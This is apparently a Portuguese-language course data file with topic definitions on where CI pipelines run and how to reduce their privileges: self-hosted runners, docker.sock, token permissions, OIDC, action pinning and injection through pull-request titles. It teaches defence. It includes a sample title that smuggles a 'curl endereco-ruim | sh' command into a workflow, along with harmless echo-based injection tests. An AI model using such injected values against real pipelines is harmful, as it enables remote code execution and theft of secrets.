    why: "A máquina do pipeline parece detalhe até o dia em que um trabalho passa só porque o anterior deixou um arquivo, ou em que a fila dobra na véspera do feriado. Hospedar a própria resolve alcance e fila, e em troca entrega a você atualização, limpeza e segurança de um computador que executa código de muita gente. Vale saber o que se ganha e o que passa a ser problema seu antes de instalar a primeira.",
    subtopics: [
      {
        id: "dv-onde-o-pipeline-roda--alugada-ou-propria",
        text: "Alugada: nasce limpa, o fornecedor atualiza, não alcança a sua rede interna e tem cota ou tamanho limitado conforme o plano. Própria: alcança o que você permitir, usa o tamanho que você der e fica por sua conta. Motivo bom para a própria: precisar de rede interna, de processador específico ou de muita máquina o dia todo. Motivo fraco: “deve ser mais rápido”, sem medir",
      },
      {
        id: "dv-onde-o-pipeline-roda--nunca-em-publico",
        text: "Não ligue máquina própria a repositório público. Qualquer pessoa pode propor uma mudança, e o pipeline executa o que ela escreveu dentro da sua rede. A documentação do GitHub diz que isso quase nunca deve ser feito. Em repositório privado o risco diminui, mas não some: quem pode propor mudança pode rodar comando naquela máquina",
      },
      {
        id: "dv-onde-o-pipeline-roda--o-que-sobra",
        text: "Na máquina que atende um trabalho atrás do outro sobra tudo: arquivo em `/tmp`, contêiner ligado, porta ocupada, biblioteca instalada, credencial gravada na pasta pessoal. Para ver, crie um trabalho que grava um arquivo e outro que o procura. A sobra tem dois efeitos: teste que passa por engano e um trabalho lendo o segredo do anterior",
      },
      {
        id: "dv-onde-o-pipeline-roda--nasce-e-morre",
        text: "A saída é a máquina que atende um trabalho e é destruída: contêiner ou máquina virtual novos, criados a cada pedido. No programa de execução do GitHub, a opção `--ephemeral` faz o registro valer para um trabalho só; limpar ou recriar a máquina continua sendo tarefa da sua automação. Em cluster, um controlador (o ARC, por exemplo) cria e apaga conforme a fila",
      },
      {
        id: "dv-onde-o-pipeline-roda--tamanho-pela-fila",
        text: "Calcule: 30 trabalhos por hora, 6 minutos cada, são 180 minutos de trabalho por hora, ou 3 máquinas ocupadas o tempo todo. Com exatamente 3, a fila cresce a qualquer variação; comece com folga e meça a espera, e não o uso do processador. O que dói é a manhã de segunda, então olhe a hora de pico, não a média do mês",
      },
      {
        id: "dv-onde-o-pipeline-roda--construir-imagem",
        text: "Para montar imagem de contêiner dentro do pipeline, o atalho é entregar ao trabalho o `/var/run/docker.sock`, e isso equivale a dar a administração da máquina: por ele se cria um contêiner que enxerga o disco inteiro. Prefira uma máquina virtual descartável ou o construtor em modo sem administrador (rootless). E confira se a ferramenta indicada ainda é mantida: o kaniko, muito citado, foi arquivado em junho de 2025",
      },
      {
        id: "dv-onde-o-pipeline-roda--ensaio-local",
        text: "O `act` roda o arquivo do GitHub Actions na sua máquina, em contêineres. Serve para pegar engano antes do envio, com limites que a página dele lista: ignora permissões, `concurrency` e prazo máximo, e a imagem usada não é igual à da máquina de verdade. Passou no `act` quer dizer que o arquivo faz sentido, e não que a segurança dele foi testada",
      },
      {
        id: "dv-onde-o-pipeline-roda--conta-de-quem-hospeda",
        text: "Antes de hospedar, escreva quem faz o quê: atualizar o sistema e o programa de execução, limpar disco, guardar o registro das máquinas que morrem, trocar o registro de entrada, atender quando a fila para. Se a máquina do pipeline cai, ninguém publica conserto. Ela é tão importante quanto o serviço, e merece o mesmo cuidado",
      },
    ],
    tools: [
      "Runner alugado, com sistema e versão escritos no arquivo",
      "`act`, para o ensaio local",
      "Contêiner ou máquina virtual descartável, se for hospedar",
    ],
    resources: [
      {
        kind: "documentacao",
        title: "GitHub: executores hospedados por você",
        url: "https://docs.github.com/pt/actions/concepts/runners/self-hosted-runners",
        free: true,
        lang: "pt-BR",
      },
      {
        kind: "documentacao",
        title: "GitHub: executores hospedados pelo GitHub",
        url: "https://docs.github.com/pt/actions/reference/runners/github-hosted-runners",
        free: true,
        lang: "pt-BR",
      },
      {
        kind: "documentacao",
        title: "GitHub: controlador que cria executores no Kubernetes",
        url: "https://docs.github.com/pt/actions/concepts/runners/actions-runner-controller",
        free: true,
        lang: "pt-BR",
      },
      {
        kind: "documentacao",
        title: "Forgejo Actions: guia de quem administra",
        url: "https://forgejo.org/docs/latest/admin/actions/",
        free: true,
        lang: "en",
        note: "Dá para montar forja e executor na própria máquina, para estudo.",
      },
      {
        kind: "ferramenta",
        title: "act: rodar o GitHub Actions na sua máquina",
        url: "https://github.com/nektos/act",
        free: true,
        lang: "en",
      },
    ],
    ai: {
      strategy:
        "Use o assistente para listar o que uma máquina reaproveitada pode guardar e para conferir a conta de capacidade. A decisão de hospedar envolve gente e plantão, coisas que ele não vê: peça que ele aponte quem faria cada tarefa e responda você.",
      prompt:
        "Estou decidindo onde rodar os nossos pipelines. Ajude com a conta e com as perguntas, sem recomendar logo de saída.\n\nRepositório: [público ou privado; quem pode propor mudança]\nTrabalhos por hora no pico: [n]. Duração mediana e pior: [min]. Espera atual na fila: [min]\nO que o pipeline precisa alcançar: [ex.: registro interno, banco de teste, nada]\nO que ele constrói: [ex.: imagem de contêiner]\nPessoas que cuidariam das máquinas: [n, e quem atende fora do horário]\n\n1. Calcule quantas máquinas ficam ocupadas no pico e quantas eu preciso para a espera ficar abaixo de [min]. Mostre a conta e a suposição sobre a chegada dos trabalhos.\n2. Liste o que um trabalho pode deixar para o seguinte numa máquina reaproveitada, com um comando para eu verificar cada item.\n3. Diga o que um estranho conseguiria, no meu caso, propondo uma mudança.\n4. Tabela de tarefas de quem hospeda: tarefa | frequência | o que acontece se ninguém fizer.\n5. Só então: qual opção você descartaria primeiro e por quê.\n\nNão cite preço: eu preencho com o valor do meu contrato.",
    },
    challenge:
      "Mostre a sobra com dois contêineres que simulam máquinas: num, rode dois “trabalhos” em sequência, o primeiro gravando `/tmp/resultado` e deixando um servidor na porta 8080, e o segundo procurando os dois; no outro cenário, crie um contêiner novo para cada trabalho. Rode o pipeline do primeiro tópico com `act` e liste três coisas do arquivo que ele ignorou ou fez diferente. Depois faça a conta de capacidade para 40 trabalhos por hora de 9 minutos. Entregue a saída dos dois cenários, a lista do `act`, a conta com a folga que você escolheu e uma decisão de meia página, com quem cuidaria de quê, inclusive num domingo.",
    mastery: [
      "Demonstra o que um trabalho deixa para o seguinte e como evitar.",
      "Calcula quantas máquinas o pico exige e explica a folga.",
      "Explica por que máquina própria e repositório público não combinam.",
      "Lista o que passa a ser tarefa da equipe ao hospedar.",
    ],
    selfCheck: [
      {
        question: "São 40 trabalhos por hora, de 9 minutos. Seis máquinas bastam?",
        answer:
          "São 360 minutos de trabalho por hora, exatamente seis máquinas ocupadas sem intervalo nenhum. Na prática os trabalhos chegam juntos, um demora mais, e a fila que se forma nunca é recuperada, porque não sobra capacidade. É preciso folga: comece com oito ou nove, meça a espera no pico e ajuste. Encurtar o trabalho de 9 para 6 minutos teria efeito parecido ao de comprar três máquinas.",
      },
      {
        question: "Por que dar ao trabalho o `docker.sock` é tão sério?",
        answer:
          "Porque quem fala com o Docker por ali pede qualquer coisa a um programa que roda como administrador. Basta criar um contêiner com o disco da máquina montado dentro para ler e alterar tudo: chaves, configuração, outros trabalhos. O isolamento do contêiner em que o trabalho roda deixa de valer. Se for preciso construir imagem, use máquina descartável ou construção sem administrador.",
      },
    ],
  }),

  defineTopic("dv-pipeline-com-pouco-poder", {
    summary:
      "Tratar o pipeline como o programa com mais acesso da empresa e reduzir esse acesso: permissão por trabalho, identidade de curta duração, código de estranho isolado e peças de terceiros travadas.",
    why: "O pipeline lê o código, tem a chave de publicação e executa, sem que ninguém olhe, o que estiver numa mudança proposta. Quem o controla não precisa invadir o servidor: publica nele, com o seu selo. E as portas são banais, como o título de uma proposta colado num comando ou uma peça pronta cuja etiqueta mudou de conteúdo. Aqui você ataca o seu próprio pipeline num repositório de teste e fecha uma porta por vez, provando que fechou.",
    subtopics: [
      {
        id: "dv-pipeline-com-pouco-poder--inventario-de-poder",
        text: "Comece pela lista do que cada trabalho alcança: segredos, permissão de escrever no repositório, registro de pacotes, nuvem, rede interna. Pergunte de cada um: o que acontece se um estranho escolher os comandos deste trabalho? O que testa código não precisa publicar; o que publica não precisa rodar o código de uma proposta. Separar os dois resolve metade do problema",
      },
      {
        id: "dv-pipeline-com-pouco-poder--permissao-declarada",
        text: "No GitHub, cada rodada recebe um token, o `GITHUB_TOKEN`. Escreva `permissions: contents: read` no topo do arquivo e aumente só no trabalho que precisa, como `packages: write` no que envia a imagem. No `actions/checkout`, `persist-credentials: false` evita que o token continue guardado na máquina, ao alcance dos passos seguintes",
      },
      {
        id: "dv-pipeline-com-pouco-poder--texto-que-vira-comando",
        text: 'O que vai entre chaves duplas, como `{{ github.event.pull_request.title }}` com o cifrão na frente, é trocado pelo texto antes de o comando rodar. Dentro de `run: echo`, um título como `ajuste"; curl endereco-ruim | sh; echo "` fecha as aspas e executa o resto. Ponha a expressão em `env:`, na variável `TITULO`, e use `echo "Título: $TITULO"`. Vale para título, nome de ramo, mensagem de commit e comentário',
      },
      {
        id: "dv-pipeline-com-pouco-poder--codigo-de-estranho",
        text: "Com o gatilho `pull_request`, a proposta vinda de cópia do repositório roda sem segredos e com token de leitura. O `pull_request_target` roda com os poderes do repositório principal: se além disso o trabalho baixa e executa o código da proposta, entregou tudo. Desde 2 de dezembro de 2026, o GitHub barra o segundo por padrão em repositório público; em privado, não. O `actions/checkout` também recusa baixar proposta de cópia nesse gatilho, mas `git fetch` escapa. Não desligue a proteção para “fazer funcionar”",
      },
      {
        id: "dv-pipeline-com-pouco-poder--identidade-curta",
        text: "Chave de nuvem guardada como segredo vale por anos e serve de qualquer lugar. Com OIDC, um padrão de identidade, o pipeline prova quem é e recebe uma credencial que vence em minutos. A segurança está na regra do outro lado: exija o repositório e também o ramo ou o ambiente. Regra que aceita qualquer ramo dá a chave a quem conseguir criar um",
      },
      {
        id: "dv-pipeline-com-pouco-poder--peca-travada",
        text: "`uses: alguem/publica@v3` aponta para uma etiqueta, que o dono, ou quem o invadiu, pode mover. Trave o conteúdo exato. A documentação do GitHub indica hoje um arquivo de trava, `.github/workflows/actions.lock`, gerado pela extensão `gh actions-lock`, que registra também as peças usadas pelas suas peças. Sem ele, fixe pelo resumo completo do commit, de 40 caracteres, com a versão num comentário. Modelo chamado de repositório alheio fica fora da trava: fixe-o também pelo resumo do commit",
      },
      {
        id: "dv-pipeline-com-pouco-poder--ambiente-protegido",
        text: "Guarde o segredo de produção num ambiente protegido, e não no repositório: só o trabalho que o declara chega perto. Escolha pelo nome os ramos aceitos, porque sem essa regra qualquer ramo o declara. No GitHub gratuito, isso só existe em repositório público; a aprovação de uma pessoa, nem no Pro e no Team vale para privado (consulta em 28/12/2026). Impeça que quem pediu aprove a si mesmo, e avise quem aprova do que deve olhar",
      },
      {
        id: "dv-pipeline-com-pouco-poder--registro-sem-segredo",
        text: "O registro troca por asteriscos o segredo que aparece igualzinho. Se um passo o corta, inverte ou põe em base64 (outra forma de escrever os mesmos dados), ele sai legível. Não imprima variáveis para investigar, não guarde um JSON inteiro como segredo e, se algo vazou, troque a chave antes de apagar o registro. Confira também os artefatos: a pasta inteira enviada pode levar o arquivo de credencial",
      },
      {
        id: "dv-pipeline-com-pouco-poder--dia-da-peca-adulterada",
        text: "Um dia uma peça que você usa aparecerá adulterada. Prepare a resposta: achar quem a usa (busca por `uses:` em todos os repositórios), que rodadas a executaram no período, que segredos elas alcançavam. Troque esses segredos, refaça os pacotes feitos ali e só depois estude o caso. Sem lista de uso e sem registro guardado, essa conta leva dias",
      },
    ],
    tools: [
      "`actionlint` e `zizmor`, que acham as falhas mais conhecidas no arquivo",
      "Repositório de teste, sem nenhum segredo de verdade",
      "`CODEOWNERS` para a pasta `.github/workflows`",
    ],
    resources: [
      {
        kind: "documentacao",
        title: "GitHub: uso seguro do Actions",
        url: "https://docs.github.com/pt/actions/reference/security/secure-use",
        free: true,
        lang: "pt-BR",
      },
      {
        kind: "documentacao",
        title: "GitHub: identidade de curta duração com OpenID Connect",
        url: "https://docs.github.com/pt/actions/concepts/security/openid-connect",
        free: true,
        lang: "pt-BR",
      },
      {
        kind: "documentacao",
        title: "GitHub: arquivo de trava das peças do pipeline",
        url: "https://docs.github.com/en/actions/concepts/security/workflow-dependency-lockfiles",
        free: true,
        lang: "en",
      },
      {
        kind: "documentacao",
        title: "OWASP: dez riscos de segurança em CI/CD",
        url: "https://owasp.org/projects/top-10-cicd-security-risks",
        free: true,
        lang: "en",
      },
      {
        kind: "ferramenta",
        title: "zizmor: análise de segurança do arquivo de pipeline",
        url: "https://docs.zizmor.sh/",
        free: true,
        lang: "en",
      },
    ],
    ai: {
      strategy:
        "Peça ao assistente um ataque possível para cada porta e teste no repositório vazio de segredos. Ele costuma dizer que está seguro porque a permissão foi declarada; cobre o caminho completo: quem controla a entrada, que linha a executa e o que ela alcança.",
      prompt:
        'Revise o poder deste pipeline como quem quer publicar código sem autorização. O repositório é meu e o teste será feito numa cópia sem segredos.\n\nArquivos em `.github/workflows`:\n```yaml\n[cole]\n```\nRepositório: [público ou privado]. Quem pode propor mudança: [descreva].\nSegredos que existem: [só os nomes].\nRegra de confiança do outro lado, se houver identidade de curta duração: [cole a condição, sem número de conta]\n\n1. Tabela por trabalho: gatilho | quem controla a entrada | permissões | segredos ao alcance | executa código da proposta? (sim ou não).\n2. Os caminhos em que uma pessoa sem permissão chega a segredo, escrita ou publicação. Para cada um, a sequência completa. Se faltar um elo, diga que não fecha.\n3. O teste inofensivo que prova cada caminho, por exemplo o título `x"; echo ALCAN$((40+2))CEI; echo "`, que só vira ALCAN42CEI no registro se for executado.\n4. O conserto, um por caminho, em até cinco linhas alteradas.\n5. O que continua aberto depois dos consertos.\n\nNão classifique por nota. Não proponha ferramenta paga. Marque como “conferir na documentação” qualquer comportamento do fornecedor de que você não tenha certeza.',
    },
    challenge:
      'Num repositório de teste, só com um segredo inventado (`ficha-de-mentira`), escreva um pipeline ruim de propósito: título da proposta dentro do `run`, permissão de escrita no topo, peça de terceiro por etiqueta e o segredo disponível para o trabalho que testa. Prove cada porta com algo inofensivo, como o título `x"; echo ALCAN$((40+2))CEI; echo "` (só quem executa a conta escreve ALCAN42CEI; com a porta fechada, o registro mostra a conta por fazer) e o segredo impresso em base64. Feche uma por vez, com um commit cada, e repita o ataque para mostrar que falhou. Rode `actionlint` e `zizmor` antes e depois. Entregue a tabela de poder, os ataques com o resultado antes e depois, o que as ferramentas não acharam e o plano de uma página para o dia da peça adulterada.',
    mastery: [
      "Lista o que cada trabalho alcança e retira o que ele não usa.",
      "Faz um texto de proposta virar comando num teste e depois impede.",
      "Explica o que muda quando o código de um estranho roda com os poderes do repositório.",
      "Descreve a resposta a uma peça adulterada, na ordem, começando pelos segredos.",
    ],
    selfCheck: [
      {
        question: "Por que passar o título por variável de ambiente resolve, se o texto é o mesmo?",
        answer:
          "Porque muda o momento em que ele entra. Na forma direta, o título é colado no comando antes de o shell o ler, e as aspas dele passam a fazer parte da linha. Pela variável, o shell lê primeiro um comando fixo e só depois substitui o valor, que é tratado como texto. Mantenha as aspas em volta de `$TITULO`, senão espaços e asteriscos ainda causam surpresa.",
      },
      {
        question: "A peça está fixada em `@v3`, de um autor confiável. Qual é o risco?",
        answer:
          "Etiqueta é um nome que pode ser movido. Se a conta do autor for invadida, `v3` passa a apontar para outro código, e a sua próxima rodada o executa sem que nada tenha mudado no seu repositório. Travar pelo conteúdo exato impede isso. Em troca, você precisa de um robô que proponha as atualizações, ou ficará preso a uma versão com falha conhecida.",
      },
      {
        question: "Com identidade de curta duração ainda há segredo para proteger?",
        answer:
          "Há menos, mas a regra de confiança virou o segredo. Se ela aceita qualquer ramo do repositório, basta criar um ramo e pedir a credencial. Se aceita a organização inteira, qualquer repositório dela serve. Amarre ao repositório, ao ramo ou ao ambiente protegido, e dê à credencial só o que a publicação exige. Teste pedindo de um ramo que deveria ser recusado.",
      },
    ],
  }),
];
